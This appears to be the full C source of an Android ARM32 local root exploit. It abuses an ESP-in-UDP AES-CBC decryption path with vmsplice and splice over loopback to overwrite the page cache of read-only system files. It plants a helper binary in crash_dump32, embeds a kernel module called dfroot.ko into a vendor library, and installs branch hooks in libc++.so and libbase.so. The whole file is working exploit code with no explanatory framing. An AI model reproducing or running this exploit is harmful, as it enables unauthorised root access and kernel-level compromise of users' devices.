#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <signal.h>
#include "aes256.h"
#include "elf_parser32.h"

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump32";

#define LIBCXX_PATH   "/system/lib/libc++.so"
#define LIBCXX_HOOK   "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_"
#define LIBCXX_CAVE   "_ZNSt3__19money_getIwNS_19istreambuf_iteratorIwNS_11char_traitsIwEEEEE8__do_getERS4_S4_bRKNS_6localeEjRjRbRKNS_5ctypeIwEERNS_10unique_ptrIwPFvPvEEERPwSM_"

#define LIBBASE_PATH  "/system/lib/libbase.so"
#define LIBBASE_HOOK  "_ZN7android4base10LogMessageD1Ev"
#define LIBBASE_CAVE  "_ZN7android4base15ParseNetAddressERKNSt3__112basic_stringIcNS1_11char_traitsIcEENS1_9allocatorIcEEEEPS7_PiSA_SA_"

static char *libcxx_ko_target;

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;

extern char libcxx_data[];
extern char libcxx_start[];
extern uint32_t libcxx_len;
extern uint32_t libcxx_ko_target_off;
extern char libcxx_orig_insn[];
extern char libcxx_jmpback[];

extern char splice_helper_start[];
extern char splice_helper_end[];

extern char dfroot_ko_start[];
extern char dfroot_ko_end[];

/* ---- ARM32 branch encoding ---- */

/* Thumb-2 B.W (T4) unconditional branch.  offset is relative to PC (source+4). */
static uint32_t encode_thumb_b_w(int32_t offset)
{
    uint32_t u = (uint32_t)offset;
    uint32_t S = (u >> 24) & 1u;
    uint32_t I1 = (u >> 23) & 1u;
    uint32_t I2 = (u >> 22) & 1u;
    uint32_t imm10 = (u >> 12) & 0x3ffu;
    uint32_t imm11 = (u >> 1) & 0x7ffu;
    uint32_t J1 = (~(I1 ^ S)) & 1u;
    uint32_t J2 = (~(I2 ^ S)) & 1u;
    uint32_t hw1 = 0xF000u | (S << 10) | imm10;
    uint32_t hw2 = 0x9000u | (J1 << 13) | (J2 << 11) | imm11;
    return hw1 | (hw2 << 16);
}

/* ---- AES/CBC page-cache primitive ---- */

static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16])
{
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

static int spawn_crash_dump(off_t offset, int write_fd, int target_fd, const char *mode)
{
    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    int pid = fork();
    if (pid < 0) { printf("fork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        if (write_fd != target_fd && dup2(write_fd, target_fd) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump32", offstr, libcxx_ko_target, mode, NULL);
        else
            execl(kCrashDump, "crashdump32", offstr, libcxx_ko_target, NULL);
        _exit(1);
    }
    int st = 0;
    int wp = (int)TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    if (wp != pid)
        printf("waitpid(%d) -> %d errno=%d (%s) st=0x%x\n",
               pid, wp, errno, strerror(errno), st);
    return st;
}

static int read_vendor_content(off_t offset, uint8_t buf[16])
{
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }
    int status = spawn_crash_dump(offset, rdpipe[1], 0, "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (status < 0) return -1;
    if (n != 16) {
        if (WIFEXITED(status))
            printf("read_vendor at 0x%lx got %d bytes: exit %d\n",
                   (long)offset, n, WEXITSTATUS(status));
        else if (WIFSIGNALED(status))
            printf("read_vendor at 0x%lx got %d bytes: signal %d\n",
                   (long)offset, n, WTERMSIG(status));
        else
            printf("read_vendor at 0x%lx got %d bytes: status 0x%x\n",
                   (long)offset, n, status);
        return -1;
    }
    return 0;
}

static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16], int use_helper)
{
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    if (use_helper) {
        int st = spawn_crash_dump(offset, pipe_wr, 1, NULL);
        if (st < 0) return -1;
        if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
            printf("splice helper failed status=0x%x\n", st);
            return -1;
        }
        int avail = 0;
        for (int tries = 0; tries < 200; tries++) {
            if (ioctl(pipe_rd, FIONREAD, &avail) == 0 && avail >= 40)
                break;
            usleep(1000);
        }
        if (avail < 40) {
            printf("helper data missing: pipe has %d bytes (expected 40)\n", avail);
            return -1;
        }
    } else {
        off64_t off = (off64_t)offset;
        if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno)); return -1;
        }
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) {
        printf("splice pipe->udp: %zd expected 40 errno=%d (%s)\n",
               s, errno, strerror(errno));
        return -1;
    }
    return 0;
}

static int patch_file_cbc(const char *path, const char *payload, size_t len,
                          size_t foff, int use_helper)
{
    if (len % 16) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!use_helper) close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            if (read_vendor_content(off, old_content) < 0) { rc = -1; break; }
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv, use_helper) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    if (!use_helper) close(file_fd);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper32\"\nsplice_helper_end:\n"
);

asm(
    ".section .rodata\n"
    ".global dfroot_ko_start\n.global dfroot_ko_end\n"
    "dfroot_ko_start:\n.incbin \"dfroot.ko\"\n"
    "dfroot_ko_end:\n"
);

static char *pad16(const char *data, size_t len, size_t *out_len)
{
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

static int patch_helper(void)
{
    size_t len;
    char *buf = pad16(splice_helper_start,
                      (size_t)(splice_helper_end - splice_helper_start), &len);
    if (!buf) { printf("patch: crash_dump32 - pad16 alloc failed\n"); return -1; }
    printf("patch: crash_dump32 <- splicehelper (%zu bytes)\n", len);
    int ret = patch_file_cbc(kCrashDump, buf, len, 0, 0);
    if (ret) { free(buf); printf("patch: crash_dump32 patch failed: %d\n", ret); return ret; }

    uint8_t verify[16];
    int vfd = open(kCrashDump, O_RDONLY);
    if (vfd >= 0) {
        ssize_t n = pread(vfd, verify, 16, 16);
        close(vfd);
        if (n == 16 && memcmp(verify, buf + 16, 16) != 0) {
            printf("patch: crash_dump32 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            free(buf);
            return -1;
        }
        if (n == 16) printf("page-cache write verified\n");
    }
    free(buf);
    return 0;
}

static int patch_ko(void)
{
    size_t len;
    char *buf = pad16(dfroot_ko_start, (size_t)(dfroot_ko_end - dfroot_ko_start), &len);
    if (!buf) { printf("patch: ko pad16 alloc failed\n"); return -1; }
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    int ret = patch_file_cbc(libcxx_ko_target, buf, len, 0, 1);
    free(buf);
    if (ret) printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
    return ret;
}

static int patch_hook(const char *lib, const char *hook_sym, const char *cave_sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, char *jmpback)
{
    size_t padded;
    char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    uint64_t hook_off = 0, hook_size = 0, cave_off = 0, cave_size = 0;
    int hook_thumb = 0, cave_thumb = 0;
    if (find_symbol_off(lib, hook_sym, &hook_off, &hook_size, &hook_thumb) != 0) {
        free(buf); return 1;
    }
    if (find_symbol_off(lib, cave_sym, &cave_off, &cave_size, &cave_thumb) != 0) {
        free(buf); return 1;
    }
    printf("%s: hook_off=0x%llx (%s), cave_off=0x%llx size=0x%llx (%s)\n",
           lib, (unsigned long long)hook_off, hook_thumb ? "thumb" : "arm",
           (unsigned long long)cave_off, (unsigned long long)cave_size,
           cave_thumb ? "thumb" : "arm");

    if (!hook_thumb) {
        printf("%s: hook symbol is not Thumb\n", lib);
        free(buf); return 1;
    }
    if (padded > cave_size) {
        printf("%s: shellcode too large for cave (%zu > %llu)\n",
               lib, padded, (unsigned long long)cave_size);
        free(buf); return 1;
    }

    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    uint32_t first_insn = 0;
    if (pread(fd, &first_insn, 4, (off_t)hook_off) != 4) {
        printf("read hook instructions failed: %s\n", strerror(errno));
        close(fd); free(buf); return -1;
    }
    close(fd);

    *(uint32_t *)(buf + (first_inst_copy - stage_data)) = first_insn;

    uint32_t shell_start_rel = (uint32_t)(stage_start - stage_data);
    uint32_t jmpback_rel = (uint32_t)(jmpback - stage_data);
    uint64_t shell_start_off = cave_off + shell_start_rel;
    uint64_t jmpback_off = cave_off + jmpback_rel;

    int64_t delta1 = (int64_t)shell_start_off - (int64_t)(hook_off + 4);
    int64_t delta2 = (int64_t)(hook_off + 4) - (int64_t)(jmpback_off + 4);
    if (delta1 < -0x1000000 || delta1 > 0xFFFFFE ||
        delta2 < -0x1000000 || delta2 > 0xFFFFFE) {
        printf("%s: branch out of range delta1=%lld delta2=%lld\n",
               lib, (long long)delta1, (long long)delta2);
        free(buf); return 1;
    }
    uint32_t hook_insn = encode_thumb_b_w((int32_t)delta1);
    *(uint32_t *)(buf + jmpback_rel) = encode_thumb_b_w((int32_t)delta2);
    printf("%s: hook_insn=0x%08x jmpback=0x%08x delta1=0x%llx\n",
           lib, hook_insn, *(uint32_t *)(buf + jmpback_rel),
           (unsigned long long)delta1);

    int ret = patch_file_cbc(lib, buf, padded, cave_off, 0);
    free(buf);
    if (ret) return ret;

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    int hfd = open(lib, O_RDONLY);
    if (hfd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); return -1; }
    if (pread(hfd, blk, 16, (off_t)aligned) != 16) {
        printf("pread trampoline failed: %s\n", strerror(errno));
        close(hfd); return -1;
    }
    close(hfd);
    if (pos > 12) {
        printf("hook offset not suitable for 4-byte patch (pos=%d)\n", pos);
        return 1;
    }
    memcpy(&blk[pos], &hook_insn, 4);
    ret = patch_file_cbc(lib, (char *)blk, 16, (size_t)aligned, 0);
    if (ret == 0)
        printf("%s: hook installed at 0x%llx\n", lib, (unsigned long long)hook_off);
    return ret;
}

static int createOrphanProcess(void)
{
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void)
{
    static const char *const candidates[] = {
        "/vendor/lib/libbinderdebug.so",
        "/vendor/lib/libstagefrighthw.so",
        "/vendor/lib/libstagefright_aidl_bufferpool2.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return candidates[0];
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len)
{
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0)
{
    fprintf(stderr, "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n", argv0);
}

static int setup(int argc, char **argv)
{
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else { usage(argv[0]); return 2; }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }

    g_encap_port = encap_port;
    g_sender_port = sender_port;
    g_spi = spi;
    g_seq = 1;
    memcpy(g_aes_key, aes_key, 32);

    const char *ko_target = detect_ko_target();
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

static int exploit(void)
{
    printf("\n=== exploit (patching files) ===\n");
    if (patch_helper()) return 3;
    if (patch_ko()) return 4;

    int ok = 0;
    if (patch_hook(LIBCXX_PATH, LIBCXX_HOOK, LIBCXX_CAVE,
                   libcxx_data, libcxx_len, libcxx_start,
                   libcxx_orig_insn, libcxx_jmpback) == 0) {
        printf("libc++ hook installed\n");
        ok = 1;
    } else {
        printf("libc++ hook attempt failed\n");
    }

    if (patch_hook(LIBBASE_PATH, LIBBASE_HOOK, LIBBASE_CAVE,
                   libcxx_data, libcxx_len, libcxx_start,
                   libcxx_orig_insn, libcxx_jmpback) == 0) {
        printf("libbase hook installed\n");
        ok = 1;
    } else {
        printf("libbase hook attempt failed\n");
    }
    if (!ok) {
        printf("no hook installed\n");
        return 5;
    }

    usleep(100000);
    createOrphanProcess();
    sleep(2);
    printf("done\n");
    return 0;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGCHLD, SIG_DFL);
    if (setup(argc, argv) != 0) return 2;
    return exploit();
}
